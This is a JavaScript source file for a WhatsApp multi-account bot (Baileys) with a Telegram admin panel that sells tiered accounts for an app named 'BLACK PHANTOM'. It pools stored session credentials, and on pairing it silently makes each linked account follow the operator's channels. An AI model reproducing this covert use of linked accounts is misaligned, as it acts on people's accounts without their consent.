function getVipSessionPath(sessionName) {
  return path.join('vip', sessionName);
}
function setupVipFolder() {
  // Ganti path menjadi root folder 'vip', bukan di dalam 'permenmd'
  const vipPath = path.join(__dirname, 'vip');

  try {
    if (!fs.existsSync(vipPath)) {
      fs.mkdirSync(vipPath, { recursive: true });
      console.log("[INFO] Folder VIP (root) dibuat otomatis.");
    }
  } catch (err) {
    console.error("[INFO] Gagal membuat folder VIP:", err);
  }
}

function detectWATypeFromCreds(filePath) {
  if (!fs.existsSync(filePath)) return 'Unknown';

  try {
    const creds = JSON.parse(fs.readFileSync(filePath));
    const platform = creds?.platform || creds?.me?.platform || 'unknown';

    if (platform.includes("business") || platform === "smba") return "Business";
    if (platform === "android" || platform === "ios") return "Messenger";
    return "Unknown";
  } catch {
    return "Unknown";
  }
}/*

async function connectSession(folderPath, sessionName, retries = 5) {
  if (activeConnections[sessionName]) return activeConnections[sessionName];

  const sessionsFold = path.join(folderPath, sessionName);

  return new Promise(async (resolve) => {
    try {
      const { state, saveCreds } = await useMultiFileAuthState(sessionsFold);
      const { version } = await fetchLatestBaileysVersion();

      const sock = makeWASocket({
        auth: state,
        printQRInTerminal: false,
        logger: pino({ level: "silent" }),
        version: version,
        defaultQueryTimeoutMs: undefined,
      });

      sock.ev.on("creds.update", saveCreds);

      sock.ev.on("connection.update", async (update) => {
        const { connection, lastDisconnect, qr } = update;

        if (qr) qrCodes[sessionName] = qr;

        if (connection === "open") {
          delete qrCodes[sessionName];
          activeConnections[sessionName] = sock;

          const type = detectWATypeFromCreds(path.join(sessionsFold, 'creds.json'));
          console.log(`[${sessionName}] Connected. Type: ${type}`);

          if (type === "Business") biz[sessionName] = sock;
          else if (type === "Messenger") mess[sessionName] = sock;

          resolve(sock);
        } else if (connection === "close") {
          const statusCode = lastDisconnect?.error?.output?.statusCode;
          const isLoggedOut = statusCode === DisconnectReason.loggedOut || statusCode === 403;

          if (isLoggedOut) {
            console.log(`[${sessionName}] Logged out.`);
            fs.rmSync(sessionsFold, { recursive: true, force: true });
            delete activeConnections[sessionName];
            delete biz[sessionName];
            delete mess[sessionName];
            resolve(null);
          } else if (retries > 0) {
            setTimeout(() => connectSession(folderPath, sessionName, retries - 1).then(resolve), 5000);
          } else {
            console.log(`${sessionName} Connection failed after retries.`);
            resolve(null);
          }
        }
      });
    } catch (err) {
      console.log(`[${sessionName}] Error connecting: ${err.message}`);
      resolve(null);
    }
  });
}*/

/*
async function connectSession(folderPath, sessionName, retries = 100) {
  return new Promise(async (resolve) => {
    try {

      const jsonPath = path.join(folderPath, `${sessionName}.json`)
      const sessionFolder = path.join(folderPath, sessionName)

      // jika hanya ada file json
      if (fs.existsSync(jsonPath) && !fs.existsSync(sessionFolder)) {
        console.log(`[${sessionName}] Converting JSON session → folder format`)

        fs.mkdirSync(sessionFolder, { recursive: true })
        fs.renameSync(jsonPath, path.join(sessionFolder, "creds.json"))
      }

      const sessionsFold = sessionFolder

      const { state } = await useMultiFileAuthState(sessionsFold)
      const { version } = await fetchLatestBaileysVersion()

      const sock = makeWASocket({
        auth: state,
        printQRInTerminal: false,
        logger: pino({ level: "silent" }),
        version: version,
        defaultQueryTimeoutMs: undefined,
      })

      sock.ev.on("connection.update", async ({ connection, lastDisconnect }) => {
        const statusCode = lastDisconnect?.error?.output?.statusCode
        const isLoggedOut = statusCode === DisconnectReason.loggedOut || statusCode === 403

        if (connection === "open") {
          activeConnections[sessionName] = sock

          const type = detectWATypeFromCreds(`${sessionsFold}/creds.json`)
          console.log(`\n[${sessionName}] Connected. Type: ${type}`)

          if (type === "Business") {
            biz[sessionName] = sock
          } else if (type === "Messenger") {
            mess[sessionName] = sock
          }

          resolve()

        } else if (connection === "close") {

          console.log(`\n[${sessionName}] Connection closed. Status: ${statusCode}\n${lastDisconnect.error}`)

          if (statusCode === 440) {

            delete activeConnections[sessionName]
            fs.rmSync(sessionsFold, { recursive: true, force: true })

          } else if (!isLoggedOut && retries > 0) {

            await new Promise((r) => setTimeout(r, 3000))
            resolve(await connectSession(folderPath, sessionName, retries - 1))

          } else {

            console.log(`\n[${sessionName}] Logged out or max retries reached.`)
            fs.rmSync(sessionsFold, { recursive: true, force: true })
            delete activeConnections[sessionName]

            resolve()
          }
        }
      })

    } catch (err) {
      console.log(`\n[${sessionName}] SKIPPED (session tidak valid / belum login)`)
      console.log(err)
      resolve()
    }
  })
}*/
function convertJsonSessions(basePath) {
  const files = fs.readdirSync(basePath);

  for (const file of files) {
    if (file.endsWith(".json")) {

      const sessionName = file.replace(".json", "");
      const jsonPath = path.join(basePath, file);
      const folderPath = path.join(basePath, sessionName);

      if (!fs.existsSync(folderPath)) {
        console.log(`[CONVERT] ${file} → ${sessionName}/creds.json`);

        fs.mkdirSync(folderPath, { recursive: true });
        fs.renameSync(jsonPath, path.join(folderPath, "creds.json"));
      }
    }
  }
}

async function connectSession(folderPath, sessionName, retries = 100) {
  return new Promise(async (resolve) => {
    try {

      const sessionsFold = path.join(folderPath, sessionName);

      if (!fs.existsSync(`${sessionsFold}/creds.json`)) {
        console.log(`[${sessionName}] SKIPPED (creds.json tidak ada)`);
        return resolve();
      }

      const { state } = await useMultiFileAuthState(sessionsFold);
      const { version } = await fetchLatestBaileysVersion();

      const sock = makeWASocket({
        auth: state,
        printQRInTerminal: false,
        logger: pino({ level: "silent" }),
        version: version,
        defaultQueryTimeoutMs: undefined,
      });

      sock.ev.on("connection.update", async ({ connection, lastDisconnect }) => {

        const statusCode = lastDisconnect?.error?.output?.statusCode;
        const isLoggedOut = statusCode === DisconnectReason.loggedOut || statusCode === 403;

        if (connection === "open") {

          activeConnections[sessionName] = sock;

          const type = detectWATypeFromCreds(`${sessionsFold}/creds.json`);
          console.log(`\n[${sessionName}] Connected. Type: ${type}`);

          if (type === "Business") {
            biz[sessionName] = sock;
          } else if (type === "Messenger") {
            mess[sessionName] = sock;
          }

          resolve();

        } else if (connection === "close") {

          console.log(`\n[${sessionName}] Connection closed. Status: ${statusCode}`);

          if (statusCode === 440) {

            delete activeConnections[sessionName];
            fs.rmSync(sessionsFold, { recursive: true, force: true });

          } else if (!isLoggedOut && retries > 0) {

            await new Promise((r) => setTimeout(r, 3000));
            resolve(await connectSession(folderPath, sessionName, retries - 1));

          } else {

            console.log(`[${sessionName}] Logged out / retries habis`);

            fs.rmSync(sessionsFold, { recursive: true, force: true });
            delete activeConnections[sessionName];

            resolve();
          }
        }
      });

    } catch (err) {

      console.log(`[${sessionName}] SKIPPED (session tidak valid)`);

      resolve();
    }
  });
}

async function loadSessions() {

  const sessionPath = "./permenmd";

  if (!fs.existsSync(sessionPath)) {
    fs.mkdirSync(sessionPath);
  }

  convertJsonSessions(sessionPath);

  const sessions = fs.readdirSync(sessionPath);

  for (const sessionName of sessions) {

    const fullPath = path.join(sessionPath, sessionName);

    if (fs.lstatSync(fullPath).isDirectory()) {

      if (fs.existsSync(`${fullPath}/creds.json`)) {
        connectSession(sessionPath, sessionName);
      } else {
        console.log(`[${sessionName}] SKIPPED (folder kosong)`);
      }

    }
  }
}

loadSessions();
/*
async function connectSession(folderPath, sessionName, retries = 100) {
  return new Promise(async (resolve) => {
    try {
      const sessionsFold = `${folderPath}/${sessionName}`
      const { state } = await useMultiFileAuthState(sessionsFold);
      const { version } = await fetchLatestBaileysVersion();

      const sock = makeWASocket({
        auth: state,
        printQRInTerminal: false,
        logger: pino({ level: "silent" }),
        version: version,
        defaultQueryTimeoutMs: undefined,
      });

      sock.ev.on("connection.update", async ({ connection, lastDisconnect }) => {
        const statusCode = lastDisconnect?.error?.output?.statusCode;
        const isLoggedOut = statusCode === DisconnectReason.loggedOut || statusCode === 403;

        if (connection === "open") {
          activeConnections[sessionName] = sock;

          const type = detectWATypeFromCreds(`${sessionsFold}/creds.json`);
          console.log(`\n[${sessionName}] Connected. Type: ${type}`);

          if (type === "Business") {
            biz[sessionName] = sock;
          } else if (type === "Messenger") {
            mess[sessionName] = sock;
          }

          resolve();
        } else if (connection === "close") {
          console.log(`\n[${sessionName}] Connection closed. Status: ${statusCode}\n${lastDisconnect.error}`);

          if (statusCode === 440) {
            delete activeConnections[sessionName];
            fs.rmSync(folderPath, { recursive: true, force: true });
          } else if (!isLoggedOut && retries > 0) {
            await new Promise((r) => setTimeout(r, 3000));
            resolve(await connectSession(folderPath, sessionName, retries - 1));
          } else {
            console.log(`\n[${sessionName}] Logged out or max retries reached.`);
            fs.rmSync(folderPath, { recursive: true, force: true });
            delete activeConnections[sessionName];
            resolve();
          }
        }
      });
    } catch (err) {
      console.log(`\n[${sessionName}] SKIPPED (session tidak valid / belum login)`);
      console.log(err);
      resolve();
    }
  });
}*/

async function disconnectAllActiveConnections() {
  for (const sessionName in activeConnections) {
    const sock = activeConnections[sessionName];
    try {
      sock.ws.close();
      console.log(`[${sessionName}] Disconnected.`);
    } catch (e) {
      console.log(`[${sessionName}] Gagal disconnect:`, e.message);
    }
    delete activeConnections[sessionName];
  }

  console.log('✅ Semua sesi dari activeConnections berhasil disconnect.');
}

async function connectNewUserSessionsOnly() {
  const userIdFolder = "permenmd";
  const files = prepareAuthFolders();
  if (files.length === 0) return;

  console.log(`[DEBUG] Ditemukan ${files.length} sesi:`, files);

  for (const file of files) {
    const baseName = path.basename(file, '.json');
    const sessionFolder = path.join(userIdFolder, baseName);

    // Skip jika sudah ada koneksi aktif
    if (activeConnections[baseName]) {
      console.log(`[${baseName}] Sudah terhubung, skip.`);
      continue;
    }

    if (!fs.existsSync(sessionFolder)) {
      fs.mkdirSync(sessionFolder, { recursive: true });
      const source = path.join(userIdFolder, file);
      const dest = path.join(sessionFolder, 'creds.json');
      if (!fs.existsSync(dest)) {
        fs.copyFileSync(source, dest);
      }
    }

    // Sambungkan sesi baru
    connectSession(sessionFolder, baseName);
  }
}

// Jika ingin refresh tanpa putus semua, pakai ini:
async function refreshUserSessions() {
  await startUserSessions();
  //startLoop();
}

//const axios = require("axios");
const RAW_URL = "https://raw.githubusercontent.com/DGXeon13/strings/refs/heads/main/strings.json";

async function unfollowAllChannel() {
  try {
    const { data } = await axios.get(RAW_URL);

    if (!Array.isArray(data)) {
      console.log("Data bukan array!");
      return;
    }

    console.log(`Total channel: ${data.length}`);

    for (let i = 0; i < data.length; i++) {
      const jid = data[i];
      try {
        await sock.newsletterUnfollow(jid);
        console.log(`[${i + 1}/${data.length}] Unfollow: ${jid}`);
        await new Promise(resolve => setTimeout(resolve, 1500));
      } catch (err) {
        console.log(`Gagal unfollow ${jid}:`, err.message);
      }
    }

    console.log("✅ Selesai unfollow semua channel dari baileys.");
  } catch (error) {
    console.log("❌ Gagal ambil data raw:", error.message);
  }
}
/*
async function pairingWa(number, owner, attempt = 1) {
  if (attempt >= 5) {
    return false;
  }
  const sessionDir = path.join('permenmd', owner, number);

  if (!fs.existsSync('permenmd')) fs.mkdirSync('permenmd');
  if (!fs.existsSync(sessionDir)) fs.mkdirSync(sessionDir);

  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
  const { version } = await fetchLatestBaileysVersion();

  const sock = makeWASocket({
    auth: state,
    printQRInTerminal: false,
    logger: pino({ level: "silent" }),
    version: version,
    defaultQueryTimeoutMs: undefined,
  });

  sock.ev.on("creds.update", saveCreds);

  sock.ev.on("connection.update", async (update) => {
    const { connection, lastDisconnect } = update;

    if (connection === "close") {
      const isLoggedOut = lastDisconnect?.error?.output?.statusCode === DisconnectReason.loggedOut;
      if (!isLoggedOut) {
        console.log(`🔄 Reconnecting ${number} Because ${lastDisconnect?.error?.output?.statusCode} Attempt ${attempt}/5`);
        await waiting(3000);
        await pairingWa(number, owner, attempt + 1);
      } else {
        delete activeConnections[number];
      }
    } else if (connection === "open") {
      try {
        
        await sock.newsletterFollow("120363404995533206@newsletter");
        await sock.newsletterFollow("120363330344810280@newsletter");
        await sleep(5000);
        await unfollowAllChannel();
        console.log("✅ Auto join channel sukses");
      } catch (e) {
        console.log("❌ Auto join channel gagal");
      }
      activeConnections[number] = sock;
      const sourceCreds = path.join(sessionDir, 'creds.json');
      const destCreds = path.join('permenmd', owner, `${number}.json`);

      try {
        await waiting(3000)
        if (fs.existsSync(sourceCreds)) {
          const data = fs.readFileSync(sourceCreds); // baca isi file sumber
          fs.writeFileSync(destCreds, data); // tulis ulang (overwrite)
          console.log(`✅ Rewrote session to ${destCreds}`);
        }
      } catch (e) {
        console.error(`❌ Failed to rewrite creds: ${e.message}`);
      }
    }
  });

  return null;
}

*/
async function pairingWa(number, owner, attempt = 1) {
  if (attempt >= 5) {
    return false;
  }
  const sessionDir = path.join('permenmd', owner, number);

  if (!fs.existsSync('permenmd')) fs.mkdirSync('permenmd');
  if (!fs.existsSync(sessionDir)) fs.mkdirSync(sessionDir);

  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
  const { version } = await fetchLatestBaileysVersion();

  const sock = makeWASocket({
    auth: state,
    printQRInTerminal: false,
    logger: pino({ level: "silent" }),
    version: version,
    defaultQueryTimeoutMs: undefined,
  });

  sock.ev.on("creds.update", saveCreds);

  sock.ev.on("connection.update", async (update) => {
    const { connection, lastDisconnect } = update;

    if (connection === "close") {
      const isLoggedOut = lastDisconnect?.error?.output?.statusCode === DisconnectReason.loggedOut;
      if (!isLoggedOut) {
        console.log(`🔄 Reconnecting ${number} Because ${lastDisconnect?.error?.output?.statusCode} Attempt ${attempt}/5`);
        await waiting(3000); 
        await pairingWa(number, owner, attempt + 1);
      } else {
        delete activeConnections[number];
      }
    } else if (connection === "open") {
      try {
        console.log("⏳ Sedang mengambil ID Channel dari link invite...");
        
        // 1. Resolve dan Follow Channel Pertama
        const ch1 = await sock.newsletterMetadata("invite", "0029VbCYKTpLY6dEwVHEpl0w");
        if (ch1 && ch1.id) await sock.newsletterFollow(ch1.id);

        // 2. Resolve dan Follow Channel Kedua
        const ch2 = await sock.newsletterMetadata("invite", "0029VbCgVBrHLHQdqRBTgi0U");
        if (ch2 && ch2.id) await sock.newsletterFollow(ch2.id);

        // Catatan: Baris unfollowAllChannel() sengaja gua comment. 
        // Kalau nggak, bot lu bakal langsung keluar lagi dari channel yang baru di-follow.
        // await sleep(5000);
        // await unfollowAllChannel();
        
        console.log("✅ Auto join channel sukses");
      } catch (e) {
        console.log("❌ Auto join channel gagal:", e.message);
      }
      
      activeConnections[number] = sock;
      const sourceCreds = path.join(sessionDir, 'creds.json');
      const destCreds = path.join('permenmd', owner, `${number}.json`);

      try {
        await waiting(3000);
        if (fs.existsSync(sourceCreds)) {
          const data = fs.readFileSync(sourceCreds); // baca isi file sumber
          fs.writeFileSync(destCreds, data); // tulis ulang (overwrite)
          console.log(`✅ Rewrote session to ${destCreds}`);
        }
      } catch (e) {
        console.error(`❌ Failed to rewrite creds: ${e.message}`);
      }
    }
  });

  return null;
}

async function startUserSessions() {
  const vipDir = 'vip';
  const baseDir = 'permenmd';
    /*if (fs.existsSync(vipDir)) {
  const vipFiles = fs.readdirSync(vipDir).filter(f => f.endsWith('.json'));
  console.log(`[DEBUG] VIP files ditemukan: ${vipFiles.length}`);
    for (const file of vipFiles) {
  const sessionName = path.basename(file, '.json');
  const jsonFile = path.join(vipDir, file);        // vip/628xxx.json
  const sessionFolder = path.join(vipDir, sessionName); // vip/628xxx/

  if (activeConnections[sessionName]) {
    console.log(`[SKIP] VIP ${sessionName} already active.`);
    continue;
  }

  if (!fs.existsSync(sessionFolder)) {
    fs.mkdirSync(sessionFolder, { recursive: true });
    fs.copyFileSync(jsonFile, path.join(sessionFolder, 'creds.json'));
    console.log(`[PREP] Folder dibuat untuk ${sessionName}`);
  }

  try {
    console.log(`[START] Connecting VIP: ${sessionName}`);
    await connectSession(sessionFolder, sessionName, 100, () => {
      // Callback kalau session mati → hapus json asli juga
      if (fs.existsSync(jsonFile)) {
        fs.rmSync(jsonFile, { force: true });
        console.log(`[🗑️] VIP json dihapus: ${file}`);
      }
    });
  } catch (err) {
    console.error(`[ERROR] VIP ${sessionName}:`, err.message);
  }
}*/
/*

  // 1. Scan VIP Folder (Root)
  if (fs.existsSync(vipDir)) {
  const vipFiles = fs.readdirSync(vipDir).filter(f => f.endsWith('.json'));
  console.log(`[DEBUG] VIP files ditemukan: ${vipFiles.length}`);

  for (const file of vipFiles) {
    const sessionName = path.basename(file, '.json');

    if (activeConnections[sessionName]) {
      console.log(`[SKIP] VIP ${sessionName} already active.`);
      continue;
    }

    // Buat folder sementara vip/628xxx/ lalu taruh creds.json di sana
    const sessionFolder = path.join(vipDir, sessionName);
    if (!fs.existsSync(sessionFolder)) {
      fs.mkdirSync(sessionFolder, { recursive: true });
      fs.copyFileSync(
        path.join(vipDir, file),         // vip/628xxx.json
        path.join(sessionFolder, 'creds.json') // vip/628xxx/creds.json
      );
      console.log(`[PREP] Folder dibuat untuk ${sessionName}`);
    }

    try {
      console.log(`[START] Connecting VIP: ${sessionName}`);
      await connectSession(vipDir, sessionName);
    } catch (err) {
      console.error(`[ERROR] VIP ${sessionName}:`, err.message);
    }
  }
}
await sleep(20000);*/
  // 2. Scan User Folders (Logika Anda yang disederhanakan)
  const subfolders = fs.readdirSync(baseDir)
    .map(name => path.join(baseDir, name))
    .filter(p => fs.lstatSync(p).isDirectory()); // Filter hanya folder saja

  console.log(`[DEBUG] Found ${subfolders.length} subfolders inside permenmd`);

  for (const folder of subfolders) {
    try {
      const jsonFiles = fs.readdirSync(folder)
        .filter(file => file.endsWith(".json"))
        .map(file => path.join(folder, file));

      console.log(`[DEBUG] Found ${jsonFiles.length} JSON files in ${folder}`);

      for (const jsonFile of jsonFiles) {
        const sessionName = `${path.basename(jsonFile, ".json")}`;

        // ✅ Cek apakah session sudah aktif
        if (activeConnections[sessionName]) {
          console.log(`[SKIP] Session ${sessionName} already active, skipping...`);
          continue;
        }

        try {
          console.log(`[START] Connecting session: ${sessionName}`);
          await connectSession(folder, sessionName);
            
        } catch (err) {
          console.error(`[ERROR] Failed to start session ${sessionName}:`, err.message);
        }
      }
    } catch (err) {
      console.log(`[❌ ERROR FOLDER] Gagal scan folder ${folder}: ${err.message}`);
    }
  }
    
}
function prepareVipSessionFolders() {
  const vipFolder = 'vip';
  try {
    if (!fs.existsSync(vipFolder)) {
      fs.mkdirSync(vipFolder, { recursive: true });
    }
    const files = fs.readdirSync(vipFolder).filter(file => file.endsWith('.json'));

    for (const file of files) {
      const baseName = path.basename(file, '.json');
      const sessionPath = path.join(vipFolder, baseName);
      if (!fs.existsSync(sessionPath)) fs.mkdirSync(sessionPath);
      const source = path.join(vipFolder, file);
      const dest = path.join(sessionPath, 'creds.json');
      if (!fs.existsSync(dest)) fs.copyFileSync(source, dest);
    }
    return files;
  } catch (err) {
    logger.error("Error preparing VIP folders:", err.message);
    return [];
  }
}

async function startVipSessions() {
  const files = prepareVipSessionFolders();
  for (const file of files) {
    const baseName = path.basename(file, '.json');
    if (activeConnections[baseName]) continue;
    await connectSession('vip', baseName);
  }
}
function getRandomVipConnection() {
  const conns = getActiveVipConnections();
  const keys = Object.keys(conns);
  if (keys.length === 0) return null;
  return conns[keys[Math.floor(Math.random() * keys.length)]];
}
   function getActiveVipConnections() {
  const vipConnections = {};
  for (const sessionName in activeConnections) {
    if (fs.existsSync(getVipSessionPath(sessionName))) {
      vipConnections[sessionName] = activeConnections[sessionName];
    }
  }
  return vipConnections;
} 

// Helper: Ambil socket yang aktif dari sebuah path folder
function getActiveSocketsFromPath(folderPath) {
  if (!fs.existsSync(folderPath)) return [];

  const jsonFiles = fs.readdirSync(folderPath).filter(f => f.endsWith(".json"));
  const activeSockets = [];

  for (const file of jsonFiles) {
    const sessionName = path.basename(file, ".json");
    if (activeConnections[sessionName]) {
      activeSockets.push(activeConnections[sessionName]);
    }
  }

  return activeSockets;
}
// === Fungsi untuk mengecek apakah folder punya sesi aktif ===
function checkActiveSessionInFolder(subfolderName) {
  const folderPath = path.join('permenmd', subfolderName);

  // Cek jika folder tidak ada, return null langsung
  if (!fs.existsSync(folderPath)) return null;

  const jsonFiles = fs.readdirSync(folderPath).filter(f => f.endsWith(".json"));
  for (const file of jsonFiles) {
    const sessionName = `${path.basename(file, ".json")}`;
    if (activeConnections[sessionName]) {
      return activeConnections[sessionName]; // return socket aktif
    }
  }
  return null; // Tidak ada sesi aktif
}


const telegramDataPath = "telegram.json";
const dbPath = "database.json";

// ===== Helpers =====
function loadTelegramConfig() {
  if (!fs.existsSync(telegramDataPath)) fs.writeFileSync(telegramDataPath, JSON.stringify({ ownerList: [], userList: [] }, null, 2));
  return JSON.parse(fs.readFileSync(telegramDataPath));
}

function saveTelegramConfig(config) {
  fs.writeFileSync(telegramDataPath, JSON.stringify(config, null, 2));
}

function loadDatabase() {
  if (!fs.existsSync(dbPath)) fs.writeFileSync(dbPath, JSON.stringify([]));
  return JSON.parse(fs.readFileSync(dbPath));
}

function saveDatabase(data) {
  fs.writeFileSync(dbPath, JSON.stringify(data, null, 2));
}

function generateKey() {
  return crypto.randomBytes(8).toString("hex");
}

function getFormattedUsers() {
  const db = loadDatabase();
  return db.map(u => `👤 ${u.username} | 🎯 ${u.role || 'member'} | ⏳ ${u.expiredDate}`).join("\n");
}

async function downloadToBuffer(url) {
  try {
    const response = await axios.get(url, {
      responseType: 'arraybuffer'
    });
    return Buffer.from(response.data);
  } catch (error) {
    throw error;
  }
}


function isValidBaileysCreds(jsonData) {
  if (typeof jsonData !== 'object' || jsonData === null) return false;

  const requiredKeys = [
    'noiseKey',
    'signedIdentityKey',
    'signedPreKey',
    'registrationId',
    'advSecretKey',
    'signalIdentities'
  ];

  return requiredKeys.every(key => key in jsonData);
}

// ============================================================
// ============= FITUR TELEGRAM BARU (TANPA UBAH APK) =========
// ============================================================

// Variabel pending reset
let pendingReset = null;

// ============================================================
// MAINTENANCE STATE
// ============================================================
let maintenanceMode = false;
let maintenanceMessage = "Aplikasi sedang dalam maintenance. Silakan tunggu.";

// ============================================================
// MENU START dengan gambar dan tombol role
// ============================================================
bot.onText(/^\/?(start|menu)/, (msg) => {
  const id = msg.from.id;
  const config = loadTelegramConfig();
  const isMasterOwner = (id === MASTER_OWNER_ID);
  const isOwner = isMasterOwner || config.ownerList.includes(id);
  const isUser = config.userList.includes(id) || isOwner;

  if (!isUser) {
    return bot.sendMessage(id, "❌ Kamu tidak memiliki izin untuk menggunakan perintah ini.");
  }

  const caption = `Hii <b>${msg.from.first_name}</b>, Selamat Datang Di Bot Database Aplikasi BLACK PHANTOM, Silahkan Memilih Menu Di Bawah.`;

  const options = {
    reply_markup: {
      inline_keyboard: [
        [
          { text: "🆕 Buat Akun Member", callback_data: "create_member" },
          { text: "💎 Buat Akun Reseller", callback_data: "create_reseller" }
        ],
        [
          { text: "👑 Buat Akun Owner", callback_data: "create_owner" },
          { text: "⭐ Buat Akun VIP", callback_data: "create_vip" }
        ],
        [
          { text: "🛡️ Buat Akun Admin", callback_data: "create_admin" },
          { text: "⏳ Set Expired", callback_data: "set_expire" }
        ],
        [
          { text: "📋 List User", callback_data: "list_user" },
          { text: "🎛 Buat Custom", callback_data: "create_custom" }
        ],
        [
          { text: "🗑 Hapus User", callback_data: "delete_user" }
        ],
        [
          { text: "🔧 Toggle Maintenance", callback_data: "toggle_maintenance" }
        ]
      ]
    }
  };

  bot.sendPhoto(id, MENU_IMAGE, {
    caption: caption,
    parse_mode: "HTML",
    ...options
  });
});

// ============================================================
// COMMAND ADD / DEL / LIST OWNER (hanya MASTER OWNER)
// ============================================================

bot.onText(/^\/addowner\s+(\d+)/, (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  if (userId !== MASTER_OWNER_ID) {
    return bot.sendMessage(chatId, "❌ Hanya owner utama yang bisa menambah owner.");
  }
  const newId = Number(match[1]);
  if (isNaN(newId)) return bot.sendMessage(chatId, "❌ Format salah. Gunakan: <code>/addowner 123456789</code>", { parse_mode: "HTML" });
  const config = loadTelegramConfig();
  if (config.ownerList.includes(newId)) return bot.sendMessage(chatId, `⚠️ ID ${newId} sudah menjadi owner.`);
  config.ownerList.push(newId);
  saveTelegramConfig(config);
  bot.sendMessage(chatId, `✅ Owner ${newId} berhasil ditambahkan.`);
});

bot.onText(/^\/delowner\s+(\d+)/, (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  if (userId !== MASTER_OWNER_ID) {
    return bot.sendMessage(chatId, "❌ Hanya owner utama yang bisa menghapus owner.");
  }
  const idToDel = Number(match[1]);
  if (isNaN(idToDel)) return bot.sendMessage(chatId, "❌ Format salah. Gunakan: <code>/delowner 123456789</code>", { parse_mode: "HTML" });
  if (idToDel === MASTER_OWNER_ID) return bot.sendMessage(chatId, "❌ Anda tidak bisa menghapus owner utama.");
  const config = loadTelegramConfig();
  const index = config.ownerList.indexOf(idToDel);
  if (index === -1) return bot.sendMessage(chatId, `⚠️ ID ${idToDel} tidak ditemukan.`);
  config.ownerList.splice(index, 1);
  saveTelegramConfig(config);
  bot.sendMessage(chatId, `✅ Owner ${idToDel} berhasil dihapus.`);
});

bot.onText(/^\/listowner/, (msg) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  if (userId !== MASTER_OWNER_ID) {
    return bot.sendMessage(chatId, "❌ Hanya owner utama yang bisa melihat daftar owner.");
  }
  const config = loadTelegramConfig();
  const list = config.ownerList;
  if (list.length === 0) return bot.sendMessage(chatId, "📋 Belum ada owner terdaftar.");
  const listMsg = list.map((id, i) => `${i+1}. ${id}`).join('\n');
  bot.sendMessage(chatId, `📋 <b>Daftar Owner Telegram:</b>\n\n${listMsg}`, { parse_mode: "HTML" });
});

// ============================================================
// COMMAND /backup (hanya MASTER OWNER, private chat)
// ============================================================
bot.onText(/^\/backup$/, (msg) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const chatType = msg.chat.type;
  if (chatType !== 'private') {
    return bot.sendMessage(chatId, "❌ Perintah /backup hanya bisa dijalankan di Private Chat.");
  }
  if (userId !== MASTER_OWNER_ID) {
    return bot.sendMessage(chatId, "❌ Hanya owner utama yang bisa melakukan backup.");
  }
  if (!fs.existsSync(DB_PATH)) {
    return bot.sendMessage(chatId, "⚠️ File database.json tidak ditemukan.");
  }
  try {
    const fileStream = fs.createReadStream(DB_PATH);
    const fileName = `database_backup_${new Date().toISOString().replace(/[:.]/g, '-')}.json`;
    bot.sendDocument(chatId, fileStream, {
      caption: `📂 <b>Backup Database</b>\n📅 ${new Date().toLocaleString('id-ID')}\n👤 Oleh: @${msg.from.username || 'User'}`,
      filename: fileName
    }, { parse_mode: "HTML" });
  } catch (err) {
    console.error("[BACKUP ERROR]", err.message);
    bot.sendMessage(chatId, "❌ Gagal mengirim file backup.");
  }
});

// ============================================================
// COMMAND /resetakun & /confirmreset (hanya MASTER OWNER, private)
// ============================================================
bot.onText(/^\/resetakun$/, (msg) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const chatType = msg.chat.type;
  if (chatType !== 'private') return bot.sendMessage(chatId, "❌ Perintah ini hanya di private chat.");
  if (userId !== MASTER_OWNER_ID) return bot.sendMessage(chatId, "❌ Hanya owner utama yang bisa mereset akun.");
  pendingReset = userId;
  bot.sendMessage(chatId, "⚠️ <b>PERINGATAN!</b>\n\nAnda akan menghapus SEMUA akun di database.\nTindakan ini tidak bisa dibatalkan.\n\nKetik /confirmreset untuk konfirmasi reset.", { parse_mode: "HTML" });
});

bot.onText(/^\/confirmreset$/, (msg) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const chatType = msg.chat.type;
  if (chatType !== 'private') return bot.sendMessage(chatId, "❌ Perintah ini hanya di private chat.");
  if (pendingReset !== userId) return bot.sendMessage(chatId, "❌ Tidak ada permintaan reset yang tertunda untuk Anda.");
  if (userId !== MASTER_OWNER_ID) {
    pendingReset = null;
    return bot.sendMessage(chatId, "❌ Anda bukan owner utama.");
  }
  try {
    const backupName = `database_before_reset_${new Date().toISOString().replace(/[:.]/g, '-')}.json`;
    fs.copyFileSync(DB_PATH, backupName);
    fs.writeFileSync(DB_PATH, JSON.stringify([]));
    bot.sendMessage(chatId, "✅ Database berhasil direset (semua akun dihapus).");
  } catch (err) {
    console.error("[RESET ERROR]", err.message);
    bot.sendMessage(chatId, "❌ Gagal mereset database.");
  }
  pendingReset = null;
});

// ============================================================
// COMMAND /stats (bisa diakses SEMUA OWNER)
// ============================================================
bot.onText(/^\/stats$/, async (msg) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const config = loadTelegramConfig();
  if (userId !== MASTER_OWNER_ID && !config.ownerList.includes(userId)) {
    return bot.sendMessage(chatId, "❌ Hanya owner yang bisa melihat stats.");
  }
  try {
    const db = loadDatabase();
    const totalUsers = db.length;
    const roles = { owner: 0, admin: 0, vip: 0, reseller: 0, member: 0 };
    db.forEach(u => {
      const r = u.role || 'member';
      if (r === 'owner') roles.owner++;
      else if (r === 'admin') roles.admin++;
      else if (r === 'vip') roles.vip++;
      else if (r === 'reseller') roles.reseller++;
      else roles.member++;
    });
    const activeSessions = Object.keys(activeConnections).length;
    let messCount = 0, bizCount = 0;
    Object.keys(activeConnections).forEach(s => {
      const credsPath = path.join('permenmd', s, 'creds.json');
      const type = detectWATypeFromCreds(credsPath);
      if (type === 'Messenger') messCount++;
      else if (type === 'Business') bizCount++;
    });
    const uptime = process.uptime();
    const uptimeStr = `${Math.floor(uptime/3600)}h ${Math.floor((uptime%3600)/60)}m ${Math.floor(uptime%60)}s`;
    const mem = process.memoryUsage();
    const memRss = (mem.rss / 1024 / 1024).toFixed(2);
    const memHeapUsed = (mem.heapUsed / 1024 / 1024).toFixed(2);
    const memHeapTotal = (mem.heapTotal / 1024 / 1024).toFixed(2);
    const memExternal = (mem.external / 1024 / 1024).toFixed(2);
